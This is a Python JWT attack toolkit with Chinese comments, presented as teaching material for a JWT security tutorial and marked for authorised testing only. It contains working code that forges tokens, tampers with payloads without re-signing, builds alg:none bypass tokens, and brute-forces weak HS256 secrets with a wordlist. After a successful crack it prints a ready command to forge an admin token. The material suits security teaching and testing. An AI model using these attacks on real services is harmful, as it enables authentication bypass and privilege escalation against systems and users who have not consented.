#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""JWT 攻防教学工具箱（配套 web/jwt-security.md）

功能：
  decode   解码 Header/Payload（演示"前两段只是 base64，人人可读"）
  verify   用密钥验证 HS256 签名（演示服务器"重算对比"流程）
  forge    用已知密钥伪造任意 Payload 的 token（弱密钥爆破后的利用）
  tamper   改 Payload 不重签（测服务器是否根本不验签）
  none     alg:none 攻击（测服务器是否见 none 跳过验签）
  crack    HS256 弱密钥爆破（内置小字典 + 可选外部字典）

仅用于授权测试。纯标准库，无需安装依赖。
"""
import argparse
import base64
import hashlib
import hmac
import json
import sys

# 内置迷你字典：实战换 rockyou.txt
BUILTIN_KEYS = ["secret", "123456", "password", "key", "admin", "jwt", "test",
                "12345678", "qwerty", "root", "shiro", "abc123", "111111", "666666"]


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64url_decode(s: str) -> bytes:
    pad = "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s + pad)


def split_token(token: str):
    parts = token.strip().split(".")
    if len(parts) != 3:
        sys.exit("[!] JWT 应该是三段用 . 连接，格式不对")
    return parts


def sign_hs256(header_b64: str, payload_b64: str, key: str) -> str:
    """签名 = HMAC-SHA256(header.payload, 密钥)，这就是'盖章'动作。"""
    msg = f"{header_b64}.{payload_b64}".encode()
    return b64url_encode(hmac.new(key.encode(), msg, hashlib.sha256).digest())


def pretty(title: str, b64: str):
    try:
        obj = json.loads(b64url_decode(b64))
        print(f"{title}: {json.dumps(obj, ensure_ascii=False, indent=2)}")
    except Exception:
        print(f"{title}: <无法解析> {b64[:60]}...")


def cmd_decode(args):
    h, p, s = split_token(args.token)
    print(f"[*] 三段结构：Header.Payload.Signature\n")
    pretty("Header ", h)
    pretty("Payload", p)
    print(f"\nSignature: {s}")
    print("\n[!] 前两段只是 base64url 编码——不是加密，任何人都能读。")


def cmd_verify(args):
    h, p, s = split_token(args.token)
    calc = sign_hs256(h, p, args.key)
    print(f"[*] 用密钥 '{args.key}' 重算签名……")
    print(f"    算出: {calc}")
    print(f"    原文: {s}")
    print("\n[+] 验证通过，token 未被篡改" if calc == s else "\n[-] 验签失败：token 被改过或密钥不对")


def parse_payload(s: str) -> dict:
    """解析 Payload：支持 JSON（{"role":"admin"}）或简写（role=admin,username=admin）。

    简写形式是为了绕开 PowerShell 对内层双引号的转义噩梦。
    """
    try:
        obj = json.loads(s)
        if isinstance(obj, dict):
            return obj
    except Exception:
        pass
    obj = {}
    for kv in s.split(","):
        k, _, v = kv.partition("=")
        if k.strip():
            obj[k.strip()] = v.strip()
    return obj


def cmd_forge(args):
    header = parse_payload(args.header) if args.header else {"alg": "HS256", "typ": "JWT"}
    payload = parse_payload(args.payload)
    h = b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    token = f"{h}.{p}.{sign_hs256(h, p, args.key)}"
    print("[+] 伪造成功（密钥正确时服务器会验签通过）：\n")
    print(token)
    print("\n[!] 用法：替换请求头 Authorization: Bearer <token> 或 Cookie 中的 token")


def cmd_tamper(args):
    h, p, s = split_token(args.token)
    obj = json.loads(b64url_decode(p))
    for kv in args.set:
        k, _, v = kv.partition("=")
        obj[k] = v
    new_p = b64url_encode(json.dumps(obj, separators=(",", ":")).encode())
    print("[+] 篡改后（签名原样不动）：\n")
    print(f"{h}.{new_p}.{s}")
    print(f"\n[*] Payload 现在是: {json.dumps(obj, ensure_ascii=False)}")
    print("[!] 发出去如果服务器照常响应 → 它根本没验签，直接越权。")


def cmd_none(args):
    h, p, _ = split_token(args.token)
    header = {"alg": "none", "typ": "JWT"}
    new_h = b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    print("[+] alg:none 变体（两种常见写法都试）：\n")
    print(f"{new_h}.{p}.")        # 空签名
    print(f"{new_h}.{p}")          # 无签名段
    print("\n[!] 发出去如果通过 → 服务器见 none 就跳过验签。")


def cmd_crack(args):
    h, p, s = split_token(args.token)
    keys = list(BUILTIN_KEYS)
    if args.wordlist:
        with open(args.wordlist, encoding="utf-8", errors="ignore") as f:
            keys += [line.strip() for line in f if line.strip()]
    print(f"[*] 开始爆破 HS256 密钥，字典 {len(keys)} 条……")
    for i, key in enumerate(keys, 1):
        if sign_hs256(h, p, key) == s:
            print(f"\n[+] 爆破成功！密钥 = {key}")
            print(f"[*] 下一步伪造管理员：")
            print(f"    python jwt_toolkit.py forge -k {key} -P username=admin,role=admin")
            return
        if i % 100000 == 0:
            print(f"    已试 {i} 条……")
    print("\n[-] 字典内没爆出来，换大字典：python jwt_toolkit.py crack <token> -w rockyou.txt")


def main():
    ap = argparse.ArgumentParser(description="JWT 攻防教学工具箱（仅授权测试）")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("decode", help="解码 token")
    p.add_argument("token")
    p.set_defaults(func=cmd_decode)

    p = sub.add_parser("verify", help="HS256 验签（演示重算对比）")
    p.add_argument("token")
    p.add_argument("-k", "--key", required=True)
    p.set_defaults(func=cmd_verify)

    p = sub.add_parser("forge", help="用密钥伪造 token")
    p.add_argument("-k", "--key", required=True)
    p.add_argument("-P", "--payload", required=True, help='如 role=admin 或 {"role":"admin"}')
    p.add_argument("-H", "--header", help='默认 {"alg":"HS256","typ":"JWT"}')
    p.set_defaults(func=cmd_forge)

    p = sub.add_parser("tamper", help="改 Payload 不重签")
    p.add_argument("token")
    p.add_argument("-s", "--set", action="append", required=True, help="k=v，可多次")
    p.set_defaults(func=cmd_tamper)

    p = sub.add_parser("none", help="alg:none 攻击")
    p.add_argument("token")
    p.set_defaults(func=cmd_none)

    p = sub.add_parser("crack", help="弱密钥爆破")
    p.add_argument("token")
    p.add_argument("-w", "--wordlist", help="外部字典文件，一行一个")
    p.set_defaults(func=cmd_crack)

    args = ap.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
